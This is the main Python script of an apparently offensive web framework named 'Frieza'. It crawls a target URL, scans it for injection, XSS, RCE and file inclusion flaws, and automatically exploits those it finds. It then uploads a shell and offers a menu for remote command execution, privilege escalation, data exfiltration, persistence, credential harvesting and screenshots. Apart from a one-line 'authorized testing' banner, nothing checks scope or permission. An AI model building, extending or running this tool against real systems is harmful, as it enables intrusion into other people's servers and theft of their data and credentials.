#!/usr/bin/env python3
# ============================================================================
# FILE: frieza/scripts/main.py - COMPLETE FINAL VERSION
# ============================================================================

import os
import sys
import time

# Add parent directory to path so we can import frieza modules
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

# Import core components
from core.crawler import Crawler
from core.scanner import Scanner
from core.exploit import Exploit
from core.utils import (
    save_results_json, 
    save_results_html, 
    save_results_csv,
    create_directory, 
    print_colored
)

# Import post-exploitation modules
from modules.post_exploitation import PostExploitation
from modules.privilege_escalation import PrivilegeEscalation
from modules.data_exfiltration import DataExfiltration
from modules.persistence import Persistence
from modules.credential_harvesting import CredentialHarvesting
from modules.network_scanning import NetworkScanning
from modules.cookie_manipulation import CookieManipulation
from modules.keylogger import Keylogger
from modules.screenshots import Screenshots
from modules.process_listing import ProcessListing
from modules.file_upload import FileUpload

from config.config import Config
import requests
import colorama
import urllib3

# Disable SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Initialize colorama for colored output
colorama.init(autoreset=True)

# Frieza ASCII Art Banner
FRIEZA_BANNER = """
  sSSs   .S_sSSs     .S    sSSs   sdSSSSSSSbs   .S_SSSs    
 d%%SP  .SS~YS%%b   .SS   d%%SP   YSSSSSSSS%S  .SS~SSSSS   
d%S'    S%S   `S%b  S%S  d%S'            S%S   S%S   SSSS  
S%S     S%S    S%S  S%S  S%S            S&S    S%S    S%S  
S&S     S%S    d*S  S&S  S&S           S&S     S%S SSSS%S  
S&S_Ss  S&S   .S*S  S&S  S&S_Ss        S&S     S&S  SSS%S  
S&S~SP  S&S_sdSSS   S&S  S&S~SP       S&S      S&S    S&S  
S&S     S&S~YSY%b   S&S  S&S         S*S       S&S    S&S  
S*b     S*S   `S%b  S*S  S*b        S*S        S*S    S&S  
S*S     S*S    S%S  S*S  S*S.     .s*S         S*S    S*S  
S*S     S*S    S&S  S*S   SSSbs   sY*SSSSSSSP  S*S    S*S  
S*S     S*S    SSS  S*S    YSSP  sY*SSSSSSSSP  SSS    S*S  
SP      SP          SP                                SP   
Y       Y           Y                                 Y    
                                                       
    Security Framework v1.0 - For Authorized Testing Only
"""


def print_banner():
    """Print the Frieza banner with colored output."""
    print_colored(FRIEZA_BANNER, 'cyan')
    print_colored("=" * 70, 'magenta')
    print_colored("🔒 Advanced Web Application Security Testing Framework", 'white')
    print_colored("=" * 70 + "\n", 'magenta')


def validate_and_check_url(url):
    """
    Validate URL format and check if reachable.
    
    Args:
        url: URL to validate
    
    Returns:
        bool: True if valid and reachable
    """
    # Basic URL validation
    if not url.startswith(('http://', 'https://')):
        print_colored("✗ Invalid URL format. Must start with http:// or https://", 'red')
        return False
    
    # Try to reach URL
    try:
        print_colored(f"⏳ Checking if {url} is reachable...", 'yellow')
        response = requests.head(url, timeout=5, allow_redirects=True, verify=False)
        print_colored(f"✓ URL is reachable (Status: {response.status_code})", 'green')
        return True
    except requests.RequestException as e:
        print_colored(f"✗ Cannot reach URL: {e}", 'red')
        retry = input(print_colored("Try again? (y/n): ", 'yellow'))
        if retry.lower() != 'y':
            return False
        return False


def get_target_url():
    """Get and validate target URL from user."""
    while True:
        print_colored("\n" + "="*70, 'cyan')
        target_url = input(print_colored("Enter target URL: ", 'yellow'))
        
        if validate_and_check_url(target_url):
            return target_url
        
        retry = input(print_colored("\nTry a different URL? (y/n): ", 'yellow'))
        if retry.lower() != 'y':
            print_colored("\nExiting...", 'red')
            sys.exit(0)


def select_vulnerabilities():
    """Let user select which vulnerabilities to scan for."""
    print_colored("\n" + "="*70, 'cyan')
    print_colored("Available Vulnerability Scans:", 'cyan')
    print_colored("="*70, 'cyan')
    
    available_vulns = [
        ("sql_injection", "SQL Injection"),
        ("xss", "Cross-Site Scripting"),
        ("rce", "Remote Code Execution"),
        ("lfi", "Local File Inclusion"),
        ("rfi", "Remote File Inclusion"),
        ("csrf", "Cross-Site Request Forgery"),
        ("path_traversal", "Path Traversal"),
        ("cookie_manipulation", "Cookie Security Issues"),
        ("all", "Scan for ALL vulnerabilities")
    ]
    
    for vuln_id, vuln_name in available_vulns:
        print_colored(f"  • {vuln_id:<25} - {vuln_name}", 'white')
    
    print_colored("\n" + "="*70 + "\n", 'cyan')
    
    vuln_input = input(print_colored("Enter vulnerabilities to scan (comma-separated, or 'all'): ", 'yellow'))
    
    if not vuln_input.strip():
        print_colored("No input provided, defaulting to 'all'", 'yellow')
        return ["all"]
    
    selected = [v.strip() for v in vuln_input.split(',')]
    return selected


def run_crawler(target_url):
    """Run the crawler phase."""
    print_colored("\n" + "="*70, 'magenta')
    print_colored("🕷️  PHASE 1: WEB CRAWLING", 'magenta')
    print_colored("="*70, 'magenta')
    
    crawler = Crawler(
        target_url,
        max_depth=Config.MAX_DEPTH,
        max_urls=Config.MAX_URLS,
        delay=Config.CRAWL_DELAY,
        respect_robots=Config.RESPECT_ROBOTS,
        print_func=print_colored
    )
    
    urls = crawler.start()
    crawler.close()
    
    return urls


def run_scanner(urls, vulnerabilities):
    """Run the scanner phase."""
    print_colored("\n" + "="*70, 'magenta')
    print_colored("🔍 PHASE 2: VULNERABILITY SCANNING", 'magenta')
    print_colored("="*70, 'magenta')
    
    scanner = Scanner(
        urls,
        timeout=Config.SCAN_TIMEOUT,
        delay=Config.SCAN_DELAY,
        print_func=print_colored
    )
    
    scan_results = scanner.scan(vulnerabilities)
    scanner.close()
    
    return scan_results


def run_exploitation(scan_results):
    """Run the exploitation phase."""
    print_colored("\n" + "="*70, 'magenta')
    print_colored("💥 PHASE 3: EXPLOITATION", 'magenta')
    print_colored("="*70, 'magenta')
    
    exploitation_results = {}
    vulnerable_count = 0
    
    for url, findings in scan_results.items():
        for vuln_type, finding in findings.items():
            # Check if vulnerable
            is_vulnerable = False
            if isinstance(finding, dict):
                is_vulnerable = finding.get('vulnerable', False)
            elif isinstance(finding, bool):
                is_vulnerable = finding
            
            if is_vulnerable:
                vulnerable_count += 1
                print_colored(f"\n🎯 Exploiting {vuln_type} on {url}", 'yellow')
                
                # Create exploit instance
                exploit = Exploit(
                    url=url,
                    vulnerability=vuln_type,
                    finding=finding if isinstance(finding, dict) else {},
                    print_func=print_colored
                )
                
                # Run exploitation
                result = exploit.exploit()
                exploitation_results[f"{url}_{vuln_type}"] = result
                
                print_colored(f"  Result: {result}", 'cyan')
    
    if vulnerable_count == 0:
        print_colored("\n✓ No exploitable vulnerabilities found!", 'green')
    else:
        print_colored(f"\n✓ Exploited {vulnerable_count} vulnerabilities", 'yellow')
    
    return exploitation_results


def post_exploitation_menu(target_url):
    """Interactive post-exploitation menu."""
    print_colored("\n" + "="*70, 'magenta')
    print_colored("🎯 PHASE 4: POST-EXPLOITATION", 'magenta')
    print_colored("="*70, 'magenta')
    
    post_exploit = PostExploitation(target_url, print_func=print_colored)
    
    # Try to upload shell first
    print_colored("\nAttempting to gain shell access...", 'yellow')
    
    if post_exploit.upload_shell():
        print_colored("\n✓ Shell access gained! Entering post-exploitation mode...\n", 'green')
        
        while True:
            print_colored("\n" + "="*70, 'cyan')
            print_colored("Post-Exploitation Menu:", 'cyan')
            print_colored("="*70, 'cyan')
            print_colored("  1.  Execute Command", 'white')
            print_colored("  2.  List Directory", 'white')
            print_colored("  3.  Download File", 'white')
            print_colored("  4.  Upload File", 'white')
            print_colored("  5.  Privilege Escalation", 'white')
            print_colored("  6.  Data Exfiltration", 'white')
            print_colored("  7.  Set Persistence", 'white')
            print_colored("  8.  Harvest Credentials", 'white')
            print_colored("  9.  Network Scan", 'white')
            print_colored("  10. Process Listing", 'white')
            print_colored("  11. Take Screenshot", 'white')
            print_colored("  0.  Exit Post-Exploitation", 'red')
            print_colored("="*70 + "\n", 'cyan')
            
            choice = input(print_colored("Select option: ", 'yellow'))
            
            if choice == '0':
                print_colored("\nExiting post-exploitation mode...", 'yellow')
                break
            
            elif choice == '1':
                cmd = input(print_colored("\nEnter command: ", 'yellow'))
                output = post_exploit.execute_command(cmd)
                print_colored(f"\n{'='*70}", 'cyan')
                print_colored("Command Output:", 'cyan')
                print_colored(f"{'='*70}", 'cyan')
                print_colored(output, 'white')
                print_colored(f"{'='*70}", 'cyan')
            
            elif choice == '2':
                path = input(print_colored("\nEnter path (default /): ", 'yellow')) or '/'
                output = post_exploit.list_directory(path)
                print_colored(f"\n{output}", 'cyan')
            
            elif choice == '3':
                remote = input(print_colored("\nRemote file path: ", 'yellow'))
                local = input(print_colored("Local save path: ", 'yellow'))
                if post_exploit.download_file(remote, local):
                    print_colored(f"\n✓ File downloaded to {local}", 'green')
                else:
                    print_colored(f"\n✗ Download failed", 'red')
            
            elif choice == '4':
                file_upload = FileUpload(target_url, print_func=print_colored)
                local = input(print_colored("\nLocal file path: ", 'yellow'))
                remote = input(print_colored("Remote destination: ", 'yellow'))
                result = file_upload.upload_file(local, remote)
                print_colored(f"\n{result}", 'cyan')
            
            elif choice == '5':
                priv_esc = PrivilegeEscalation(target_url, print_func=print_colored)
                result = priv_esc.exploit()
                print_colored(f"\n{result}", 'cyan')
            
            elif choice == '6':
                data_exfil = DataExfiltration(target_url, print_func=print_colored)
                file_path = input(print_colored("\nFile to exfiltrate: ", 'yellow'))
                data = data_exfil.exfiltrate(file_path)
                print_colored(f"\n{'='*70}", 'cyan')
                print_colored("Exfiltrated Data:", 'cyan')
                print_colored(f"{'='*70}", 'cyan')
                print_colored(data[:1000], 'white')  # Show first 1000 chars
                if len(data) > 1000:
                    print_colored(f"\n... (truncated, total {len(data)} characters)", 'yellow')
                print_colored(f"{'='*70}", 'cyan')
            
            elif choice == '7':
                persistence = Persistence(target_url, print_func=print_colored)
                if persistence.set_persistence():
                    print_colored("\n✓ Persistence established!", 'green')
                else:
                    print_colored("\n✗ Persistence setup failed", 'red')
            
            elif choice == '8':
                cred_harvest = CredentialHarvesting(target_url, print_func=print_colored)
                creds = cred_harvest.harvest()
                print_colored(f"\n{'='*70}", 'cyan')
                print_colored("Harvested Credentials:", 'cyan')
                print_colored(f"{'='*70}", 'cyan')
                for key, value in creds.items():
                    if isinstance(value, list):
                        print_colored(f"  {key}: {len(value)} items", 'white')
                    elif isinstance(value, dict):
                        print_colored(f"  {key}: {len(value)} entries", 'white')
                    else:
                        print_colored(f"  {key}: {value}", 'white')
                print_colored(f"{'='*70}", 'cyan')
            
            elif choice == '9':
                net_scan = NetworkScanning(target_url, print_func=print_colored)
                network = input(print_colored("\nNetwork to scan (e.g., 192.168.1.0/24): ", 'yellow'))
                result = net_scan.scan_network(network)
                print_colored(f"\n{result}", 'cyan')
            
            elif choice == '10':
                proc_list = ProcessListing(target_url, print_func=print_colored)
                processes = proc_list.list_processes()
                print_colored(f"\n{processes[:2000]}", 'cyan')  # Show first 2000 chars
            
            elif choice == '11':
                screenshot = Screenshots(target_url, print_func=print_colored)
                result = screenshot.take_screenshot()
                print_colored(f"\n{result}", 'cyan')
                
                if "saved" in result.lower():
                    download = input(print_colored("\nDownload screenshot? (y/n): ", 'yellow'))
                    if download.lower() == 'y':
                        local_path = input(print_colored("Local save path: ", 'yellow'))
                        download_result = screenshot.download_screenshot(local_path)
                        print_colored(download_result, 'cyan')
            
            else:
                print_colored("\n✗ Invalid option", 'red')
    
    else:
        print_colored("\n⚠ Could not gain shell access for post-exploitation", 'yellow')
        print_colored("  Possible reasons:", 'yellow')
        print_colored("  - No file upload functionality available", 'yellow')
        print_colored("  - Upload restrictions in place", 'yellow')
        print_colored("  - Try manual exploitation or different attack vectors", 'yellow')


def generate_reports(target_url, scan_results, start_time):
    """Generate and save reports."""
    print_colored("\n" + "="*70, 'magenta')
    print_colored("📊 GENERATING REPORTS", 'magenta')
    print_colored("="*70, 'magenta')
    
    # Create output directory
    create_directory(Config.OUTPUT_DIR)
    
    # Calculate scan duration
    scan_duration = time.time() - start_time
    scan_stats = {'duration': scan_duration}
    
    # Generate reports
    print_colored("\nGenerating reports in multiple formats...", 'cyan')
    
    try:
        json_file = save_results_json(scan_results, Config.OUTPUT_DIR)
        print_colored(f"  ✓ JSON report saved: {json_file}", 'green')
    except Exception as e:
        print_colored(f"  ✗ JSON report failed: {e}", 'red')
    
    try:
        csv_file = save_results_csv(scan_results, Config.OUTPUT_DIR)
        print_colored(f"  ✓ CSV report saved: {csv_file}", 'green')
    except Exception as e:
        print_colored(f"  ✗ CSV report failed: {e}", 'red')
    
    try:
        html_file = save_results_html(
            scan_results, 
            Config.OUTPUT_DIR, 
            target_url=target_url, 
            scan_stats=scan_stats
        )
        print_colored(f"  ✓ HTML report saved: {html_file}", 'green')
        abs_path = os.path.abspath(html_file)
        print_colored(f"    📄 Open in browser: file://{abs_path}", 'cyan')
    except Exception as e:
        print_colored(f"  ✗ HTML report failed: {e}", 'red')
    
    print_colored(f"\n{'='*70}", 'magenta')


def main():
    """Main function - orchestrates the entire framework."""
    # Print banner
    print_banner()
    
    # Start time
    start_time = time.time()
    
    try:
        # Step 1: Get target URL
        target_url = get_target_url()
        
        # Step 2: Select vulnerabilities to scan
        vulnerabilities = select_vulnerabilities()
        
        # Step 3: Run crawler
        urls = run_crawler(target_url)
        
        # If no URLs found, ask if user wants to continue
        if not urls or not urls.get('all'):
            print_colored("\n⚠ Warning: No URLs discovered during crawling", 'yellow')
            continue_scan = input(print_colored("Continue with direct URL scan? (y/n): ", 'yellow'))
            if continue_scan.lower() != 'y':
                print_colored("\nExiting...", 'red')
                return
            urls = {'all': [target_url], 'with_params': [target_url], 'forms': [], 'without_params': [], 'robots_disallowed': []}
        
        # Step 4: Run scanner
        scan_results = run_scanner(urls, vulnerabilities)
        
        # Step 5: Run exploitation
        exploitation_results = run_exploitation(scan_results)
        
        # Step 6: Ask about post-exploitation
        print_colored("\n" + "="*70, 'cyan')
        post_exploit_choice = input(print_colored("Enter post-exploitation mode? (y/n): ", 'yellow'))
        if post_exploit_choice.lower() == 'y':
            post_exploitation_menu(target_url)
        
        # Step 7: Generate reports
        generate_reports(target_url, scan_results, start_time)
        
        # Final summary
        total_time = time.time() - start_time
        print_colored(f"\n{'='*70}", 'green')
        print_colored(f"✓ SCAN COMPLETE!", 'green')
        print_colored(f"  Total time: {total_time:.2f} seconds ({total_time/60:.2f} minutes)", 'cyan')
        print_colored(f"  Target: {target_url}", 'cyan')
        print_colored(f"  Reports saved to: {Config.OUTPUT_DIR}/", 'cyan')
        print_colored(f"{'='*70}\n", 'green')
        
    except KeyboardInterrupt:
        print_colored("\n\n✗ Scan interrupted by user (Ctrl+C)", 'red')
        print_colored("Exiting gracefully...\n", 'yellow')
        sys.exit(0)
    
    except Exception as e:
        print_colored(f"\n\n✗ Fatal error occurred:", 'red')
        print_colored(f"{str(e)}\n", 'red')
        
        # Show traceback in debug mode
        import traceback
        print_colored("Full error trace:", 'yellow')
        print_colored(traceback.format_exc(), 'red')
        sys.exit(1)


if __name__ == "__main__":
    main()